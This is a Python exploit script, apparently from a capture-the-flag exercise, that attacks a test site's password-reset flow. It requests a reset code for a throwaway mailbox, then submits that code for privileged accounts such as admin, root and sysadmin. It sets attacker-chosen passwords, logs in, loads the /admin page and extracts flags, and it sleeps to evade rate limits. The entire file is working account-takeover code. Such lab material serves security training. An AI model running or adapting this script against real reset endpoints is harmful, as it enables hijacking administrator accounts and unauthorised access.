import ns, re, random, time, sys

def getflag(h):
    return [x for x in re.findall(r'[Ff][Ll][Aa][Gg]\{[^}]*\}', h) if 'padding' not in x and 'ui-mono' not in x]

def run():
    M="sfx%d"%random.randint(10000,99999)
    emM=M+"@mail.northstar.test"
    n=ns.NS()
    c,oh=ns.openmail(n,M)
    if "Too many" in ns.strip(oh): print("mailbox RATE LIMITED"); return None
    n.req("/api/reset/request",{"email":emM})
    s=ns.strip(ns.readmail(n,M))
    if "Too many" in s: print("mailbox RATE LIMITED on read"); return None
    pairs=re.findall(r'code is (\d{6})\. It expires in 5 minutes and can be used once\.\s*(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})', s)
    if not pairs: print("no code for M"); return None
    pairs.sort(key=lambda x:x[1]); code=pairs[-1][0]
    print("readable code for %s = %s"%(emM,code))
    # control: does this code reset M itself?
    ctrl=ns.NS(); c,h=ctrl.req("/reset/complete",{"email":emM,"code":code,"password":"CtrlPw_9!"})
    print("control (reset M with own code):", "OK" if "Password changed" in ns.strip(h) else "rejected")
    # now get a FRESH code (control consumed it), request again
    n.req("/api/reset/request",{"email":emM})
    s=ns.strip(ns.readmail(n,M))
    pairs=re.findall(r'code is (\d{6})\. It expires in 5 minutes and can be used once\.\s*(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})', s)
    pairs.sort(key=lambda x:x[1]); code=pairs[-1][0]
    print("fresh code for cross-test =", code)
    # cross-account: use M's code to reset privileged accounts
    for target in ["admin","administrator","root","manager","sysadmin","superadmin"]:
        emT=target+"@mail.northstar.test"
        t=ns.NS()
        c,h=t.req("/reset/complete",{"email":emT,"code":code,"password":"Xpwn_%s_9!"%target})
        msg=ns.strip(h)
        if "Password changed" in msg:
            print(">>> CROSS-RESET WORKED for %s"%emT)
            l=ns.NS(); l.req("/login",{"email":emT,"password":"Xpwn_%s_9!"%target})
            c,h=l.req("/admin")
            fl=getflag(h)
            print("   /admin=%s: %s"%(c, ns.strip(h)[ns.strip(h).find('Email client')+12:][:160]))
            if fl: print("   >>>>> FLAG:", fl); return fl
        else:
            print("   %s: %s"%(emT, "invalid/expired" if "invalid or expired" in msg else msg[msg.find('Email client')+12:][:50]))
    return None

if __name__=="__main__":
    wait=int(sys.argv[1]) if len(sys.argv)>1 else 620
    print("sleeping %ds for rate limits..."%wait); sys.stdout.flush()
    time.sleep(wait)
    run()
